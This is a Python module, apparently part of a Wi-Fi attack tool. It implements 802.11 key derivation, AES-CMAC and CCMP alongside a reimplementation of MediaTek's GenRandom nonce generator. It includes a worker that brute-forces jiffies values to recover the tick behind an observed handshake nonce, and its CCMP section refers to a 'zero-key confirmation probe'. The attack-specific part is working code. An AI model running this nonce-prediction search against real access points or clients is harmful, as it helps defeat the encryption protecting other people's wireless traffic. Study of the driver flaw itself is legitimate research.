"""Key derivation, nonce prediction and CCMP helpers (pure Python, standard library only)."""
import functools, hashlib, hmac, struct


def kdf_sha256(key, label, context, bits):
    """IEEE 802.11 KDF (HMAC-SHA256), used by AKM 6 and AKM 8 (SAE)."""
    out = b''; i = 1
    while len(out) * 8 < bits:
        out += hmac.new(key, struct.pack('<H', i) + label + context + struct.pack('<H', bits), hashlib.sha256).digest(); i += 1
    return out[:bits // 8]


def _ptk_data(aa, spa, anonce, snonce):
    return min(aa, spa) + max(aa, spa) + min(anonce, snonce) + max(anonce, snonce)


def ptk_sha256(pmk, aa, spa, anonce, snonce):
    """PTK for AKM 8 (SAE): KCK = [0:16], KEK = [16:32], TK = [32:48]."""
    return kdf_sha256(pmk, b'Pairwise key expansion', _ptk_data(aa, spa, anonce, snonce), 384)


# ---- MediaTek GenRandom: PRF-SHA1(0^32, "Init Counter", MAC || jiffies || previous || round) ----
GENRANDOM_ROUNDS = 32


def _hmac_sha1_bases(key):
    if len(key) > 64: key = hashlib.sha1(key).digest()
    key = key.ljust(64, b'\0')
    return (hashlib.sha1(bytes(x ^ 0x36 for x in key)),
            hashlib.sha1(bytes(x ^ 0x5c for x in key)))


# GenRandom uses HMAC-SHA1 with the all-zero key.  Feed the padded key block through
# SHA-1 once and resume those states for every candidate instead of rebuilding HMAC.
_GEN_INNER, _GEN_OUTER = _hmac_sha1_bases(bytes(64))
_GEN_PREFIX = b'Init Counter\x00'
_GEN_ROUND_SUFFIX = tuple(struct.pack('<H', round_no) + bytes([counter])
                          for round_no in range(GENRANDOM_ROUNDS) for counter in (0, 1))


def _gen_inner(mac, tick, bits=64):
    h = _GEN_INNER.copy()
    h.update(_GEN_PREFIX); h.update(mac); h.update(struct.pack('<Q', tick & ((1 << bits) - 1)))
    return h


def _gen_round(inner, previous, round_no):
    """One PRF-SHA1 round, returning the 32 bytes used as the next chained value."""
    suffix0 = _GEN_ROUND_SUFFIX[round_no * 2]
    suffix1 = _GEN_ROUND_SUFFIX[round_no * 2 + 1]
    h = inner.copy(); h.update(previous); h.update(suffix0)
    o = _GEN_OUTER.copy(); o.update(h.digest()); first = o.digest()
    h = inner.copy(); h.update(previous); h.update(suffix1)
    o = _GEN_OUTER.copy(); o.update(h.digest()); second = o.digest()
    return first + second[:12]


@functools.lru_cache(maxsize=8192)
def gen_random(mac, tick, slip_round=None, bits=64):
    """GenRandom(mac, tick), optionally with one jiffies increment before round `slip_round`.

    The driver reads jiffies in every round. If the tick advances at round r, rounds 0..r-1 use
    `tick` and rounds r..31 use `tick + 1`; that candidate is represented by slip_round=r.
    """
    if len(mac) != 6: raise ValueError('GenRandom MAC must be 6 bytes')
    if bits not in (32, 64): raise ValueError('jiffies width must be 32 or 64')
    if slip_round is not None and not 0 <= slip_round < GENRANDOM_ROUNDS:
        raise ValueError('slip_round must be in 0..31')
    mask = (1 << bits) - 1
    tick &= mask
    first = None if slip_round == 0 else _gen_inner(mac, tick, bits)
    second = _gen_inner(mac, (tick + 1) & mask, bits) if slip_round is not None else None
    res = bytes(32)
    for round_no in range(GENRANDOM_ROUNDS):
        inner = second if slip_round is not None and round_no >= slip_round else first
        res = _gen_round(inner, res, round_no)
    return res


@functools.lru_cache(maxsize=2048)
def gen_random_candidates(mac, tick, bits=64):
    """All no-slip/one-slip outputs for a tick, sharing the common all-tick prefix.

    Returns a tuple of (slip_round, nonce), with slip_round None meaning no rollover. Computing
    all 32 slip positions independently would repeat 1024 rounds; this shares prefixes and needs
    560 rounds. Boundary duplicates (slip 0 == no-slip at tick+1) are left for the caller to dedupe.
    """
    if len(mac) != 6: raise ValueError('GenRandom MAC must be 6 bytes')
    if bits not in (32, 64): raise ValueError('jiffies width must be 32 or 64')
    mask = (1 << bits) - 1
    tick &= mask
    first = _gen_inner(mac, tick, bits)
    prefix = [bytes(32)]
    for round_no in range(GENRANDOM_ROUNDS):
        prefix.append(_gen_round(first, prefix[-1], round_no))
    out = [(None, prefix[GENRANDOM_ROUNDS])]
    second = _gen_inner(mac, (tick + 1) & mask, bits)
    for slip_round in range(GENRANDOM_ROUNDS):
        res = prefix[slip_round]
        for round_no in range(slip_round, GENRANDOM_ROUNDS):
            res = _gen_round(second, res, round_no)
        out.append((slip_round, res))
    return tuple(out)


def gen_random_search_range(task):
    """Worker entry point for an exhaustive nonce search over one tick range.

    task = (mac, nonce, start, stop, bits, include_slips). Returns ((tick, slip), start, stop),
    where slip is None for the no-slip pass, or (None, start, stop) when there is no match.
    """
    mac, nonce, start, stop, bits, include_slips = task
    if not include_slips:
        for tick in range(start, stop):
            if gen_random(mac, tick, bits=bits) == nonce:
                return (tick, None), start, stop
    else:
        for tick in range(start, stop):
            for slip, candidate in gen_random_candidates(mac, tick, bits=bits)[1:]:
                if candidate == nonce:
                    if slip == 0:
                        return ((tick + 1) & ((1 << bits) - 1), None), start, stop
                    return (tick, slip), start, stop
    return None, start, stop


# ---- AES-128 encryption and AES-CMAC (EAPOL-Key MIC for AKM 8) ----
def _xt(a): return ((a << 1) ^ 0x1b) & 0xff if a & 0x80 else a << 1


def _mk_sbox():
    p = q = 1; s = [0] * 256
    while True:
        p = p ^ ((p << 1) & 0xff) ^ (0x1b if p & 0x80 else 0)
        q ^= q << 1; q ^= q << 2; q ^= q << 4; q &= 0xff
        if q & 0x80: q ^= 0x09
        x = q ^ (((q << 1) | (q >> 7)) & 0xff) ^ (((q << 2) | (q >> 6)) & 0xff) ^ (((q << 3) | (q >> 5)) & 0xff) ^ (((q << 4) | (q >> 4)) & 0xff)
        s[p] = x ^ 0x63
        if p == 1: break
    s[0] = 0x63
    return s


_SBOX = _mk_sbox()


def _mul(a, b):
    r = 0
    while b:
        if b & 1: r ^= a
        a = _xt(a); b >>= 1
    return r


def _expand_words(key):
    if len(key) != 16: raise ValueError('AES-128 key must be 16 bytes')
    w = [int.from_bytes(key[i:i + 4], 'big') for i in range(0, 16, 4)]
    rc = 1
    for i in range(4, 44):
        t = w[i - 1]
        if i % 4 == 0:
            t = (t << 8 & 0xffffffff) | (t >> 24)
            t = (_SBOX[t >> 24] << 24) | (_SBOX[t >> 16 & 0xff] << 16) | (_SBOX[t >> 8 & 0xff] << 8) | _SBOX[t & 0xff]
            t ^= rc << 24; rc = _xt(rc)
        w.append(w[i - 4] ^ t)
    return tuple(tuple(w[r * 4:r * 4 + 4]) for r in range(11))


def _make_aes_tables():
    tables = []
    for rotation in range(4):
        table = []
        for value in range(256):
            s = _SBOX[value]
            column = (_mul(s, 2), s, s, _mul(s, 3))
            if rotation: column = column[-rotation:] + column[:-rotation]
            table.append(int.from_bytes(bytes(column), 'big'))
        tables.append(tuple(table))
    return tuple(tables)


_AES_T = _make_aes_tables()


def _aes_encrypt_words(rk, blk):
    s0, s1, s2, s3 = struct.unpack('>4I', blk)
    s0 ^= rk[0][0]; s1 ^= rk[0][1]; s2 ^= rk[0][2]; s3 ^= rk[0][3]
    t0, t1, t2, t3 = _AES_T
    for r in range(1, 10):
        k = rk[r]
        s0, s1, s2, s3 = (
            t0[s0 >> 24] ^ t1[s1 >> 16 & 0xff] ^ t2[s2 >> 8 & 0xff] ^ t3[s3 & 0xff] ^ k[0],
            t0[s1 >> 24] ^ t1[s2 >> 16 & 0xff] ^ t2[s3 >> 8 & 0xff] ^ t3[s0 & 0xff] ^ k[1],
            t0[s2 >> 24] ^ t1[s3 >> 16 & 0xff] ^ t2[s0 >> 8 & 0xff] ^ t3[s1 & 0xff] ^ k[2],
            t0[s3 >> 24] ^ t1[s0 >> 16 & 0xff] ^ t2[s1 >> 8 & 0xff] ^ t3[s2 & 0xff] ^ k[3])
    s = _SBOX; k = rk[10]
    return struct.pack(
        '>4I',
        ((s[s0 >> 24] << 24) | (s[s1 >> 16 & 0xff] << 16) | (s[s2 >> 8 & 0xff] << 8) | s[s3 & 0xff]) ^ k[0],
        ((s[s1 >> 24] << 24) | (s[s2 >> 16 & 0xff] << 16) | (s[s3 >> 8 & 0xff] << 8) | s[s0 & 0xff]) ^ k[1],
        ((s[s2 >> 24] << 24) | (s[s3 >> 16 & 0xff] << 16) | (s[s0 >> 8 & 0xff] << 8) | s[s1 & 0xff]) ^ k[2],
        ((s[s3 >> 24] << 24) | (s[s0 >> 16 & 0xff] << 16) | (s[s1 >> 8 & 0xff] << 8) | s[s2 & 0xff]) ^ k[3])


def _dbl(b):
    v = int.from_bytes(b, 'big') << 1
    if v >> 128: v = (v & ((1 << 128) - 1)) ^ 0x87
    return v.to_bytes(16, 'big')


def aes_cmac(key, msg):
    rk = _expand_words(key)
    L = _aes_encrypt_words(rk, b'\0' * 16); k1 = _dbl(L); k2 = _dbl(k1)
    n = max(1, (len(msg) + 15) // 16)
    if msg and len(msg) % 16 == 0:
        last = bytes(a ^ b for a, b in zip(msg[-16:], k1))
    else:
        r = msg[(n - 1) * 16:] + b'\x80'; r += b'\0' * (16 - len(r)); last = bytes(a ^ b for a, b in zip(r, k2))
    x = b'\0' * 16
    for i in range(n - 1):
        x = _aes_encrypt_words(rk, bytes(a ^ b for a, b in zip(x, msg[16 * i:16 * i + 16])))
    return _aes_encrypt_words(rk, bytes(a ^ b for a, b in zip(x, last)))


def mic_aes_cmac(kck, eapol):
    return aes_cmac(kck, eapol)[:16]


# ---- AES-CCM and the 802.11 CCMP encapsulation used by the zero-key confirmation probe ----
def _xor(a, b):
    return bytes(x ^ y for x, y in zip(a, b))


def _ccm_lengths(nonce, plaintext_len, aad_len, tag_len):
    if not 7 <= len(nonce) <= 13: raise ValueError('CCM nonce must be 7..13 bytes')
    if tag_len not in (4, 6, 8, 10, 12, 14, 16): raise ValueError('bad CCM tag length')
    length_len = 15 - len(nonce)
    if plaintext_len >= 1 << (8 * length_len): raise ValueError('CCM plaintext too long')
    return length_len


def _ccm_aad_blocks(aad):
    if not aad: return b''
    if len(aad) < 0xff00:
        encoded = struct.pack('>H', len(aad)) + aad
    else:
        encoded = b'\xff\xfe' + struct.pack('>I', len(aad)) + aad
    return encoded + bytes(-len(encoded) % 16)


def _ccm_tag(rk, nonce, plaintext, aad, tag_len):
    length_len = 15 - len(nonce)
    flags = (0x40 if aad else 0) | ((tag_len - 2) // 2 << 3) | (length_len - 1)
    b0 = bytes([flags]) + nonce + len(plaintext).to_bytes(length_len, 'big')
    x = _aes_encrypt_words(rk, b0)
    aad_blocks = _ccm_aad_blocks(aad)
    for off in range(0, len(aad_blocks), 16):
        x = _aes_encrypt_words(rk, _xor(x, aad_blocks[off:off + 16]))
    padded = plaintext + bytes(-len(plaintext) % 16)
    for off in range(0, len(padded), 16):
        x = _aes_encrypt_words(rk, _xor(x, padded[off:off + 16]))
    return x[:tag_len]


def _ccm_crypt(rk, nonce, data, tag_len):
    length_len = 15 - len(nonce)
    out = bytearray()
    for counter in range(1, (len(data) + 15) // 16 + 1):
        a = bytes([length_len - 1]) + nonce + counter.to_bytes(length_len, 'big')
        stream = _aes_encrypt_words(rk, a)
        block = data[len(out):len(out) + 16]
        out += _xor(block, stream[:len(block)])
    return bytes(out)


def aes_ccm_encrypt(key, nonce, plaintext, aad=b'', tag_len=8):
    """NIST AES-CCM encryption, returning ciphertext || authentication tag."""
    length_len = _ccm_lengths(nonce, len(plaintext), len(aad), tag_len)
    rk = _expand_words(key)
    tag = _ccm_tag(rk, nonce, plaintext, aad, tag_len)
    s0 = _aes_encrypt_words(rk, bytes([length_len - 1]) + nonce + bytes(length_len))
    return _ccm_crypt(rk, nonce, plaintext, tag_len) + _xor(tag, s0[:tag_len])


def aes_ccm_decrypt(key, nonce, ciphertext, aad=b'', tag_len=8):
    """NIST AES-CCM decryption; returns plaintext, or None when the tag does not verify."""
    if len(ciphertext) < tag_len: return None
    _ccm_lengths(nonce, len(ciphertext) - tag_len, len(aad), tag_len)
    rk = _expand_words(key)
    plaintext = _ccm_crypt(rk, nonce, ciphertext[:-tag_len], tag_len)
    tag = _ccm_tag(rk, nonce, plaintext, aad, tag_len)
    s0 = _aes_encrypt_words(rk, bytes([15 - len(nonce) - 1]) + nonce + bytes(15 - len(nonce)))
    if not hmac.compare_digest(ciphertext[-tag_len:], _xor(tag, s0[:tag_len])): return None
    return plaintext


def _header_parts(header):
    if len(header) < 24: raise ValueError('short 802.11 header')
    fc0, fc1 = header[0], header[1]
    if fc0 & 0x0c != 0x08: raise ValueError('not an 802.11 data frame')
    a4 = fc1 & 0x03 == 0x03
    qos = bool(fc0 & 0x80)
    hlen = 24 + (6 if a4 else 0) + (2 if qos else 0)
    if fc1 & 0x80: hlen += 4                                                   # HT Control
    return fc0, fc1, a4, qos, hlen


def ccmp_aad(header):
    """802.11 CCMP AAD: masked FC, A1/A2/A3, masked sequence control, optional A4/QoS."""
    fc0, fc1, a4, qos, hlen = _header_parts(header)
    aad = bytearray(22 + (6 if a4 else 0) + (2 if qos else 0))
    aad[0] = fc0 if not qos else fc0 & 0x8f
    aad[1] = (fc1 & 0xc7) | 0x40
    aad[2:20] = header[4:22]
    aad[20] = header[22] & 0x0f
    aad[21] = 0
    off = 22
    if a4:
        aad[off:off + 6] = header[24:30]; off += 6
    if qos:
        qos_off = 30 if a4 else 24
        aad[off] = header[qos_off] & 0x0f
        aad[off + 1] = 0
    return bytes(aad)


def ccmp_nonce(header, pn):
    fc0, fc1, a4, qos, hlen = _header_parts(header)
    priority = 0
    if qos:
        qos_off = 30 if a4 else 24
        priority = header[qos_off] & 0x0f
    return bytes([priority]) + header[10:16] + (pn & 0xffffffffffff).to_bytes(6, 'big')


def ccmp_header(pn, key_id=0):
    pn = pn & 0xffffffffffff
    return bytes([pn & 0xff, (pn >> 8) & 0xff, 0, 0x20 | (key_id & 3) << 6,
                  (pn >> 16) & 0xff, (pn >> 24) & 0xff, (pn >> 32) & 0xff, (pn >> 40) & 0xff])


def ccmp_encrypt(tk, header, plaintext, pn=1, key_id=0):
    """CCMP-encrypt an 802.11 data payload. `header` must include the Protected bit."""
    return ccmp_header(pn, key_id) + aes_ccm_encrypt(tk, ccmp_nonce(header, pn), plaintext, ccmp_aad(header), 8)


def ccmp_decrypt(tk, frame):
    """CCMP-decrypt a complete 802.11 data frame, or return None when malformed/MIC failure."""
    try:
        fc0, fc1, a4, qos, hlen = _header_parts(frame)
        if not fc1 & 0x40 or len(frame) < hlen + 16: return None
        ch = frame[hlen:hlen + 8]
        if not ch[3] & 0x20: return None
        pn = ch[0] | ch[1] << 8 | ch[4] << 16 | ch[5] << 24 | ch[6] << 32 | ch[7] << 40
        header = frame[:hlen]
        return aes_ccm_decrypt(tk, ccmp_nonce(header, pn), frame[hlen + 8:], ccmp_aad(header), 8)
    except (ValueError, IndexError, struct.error):
        return None
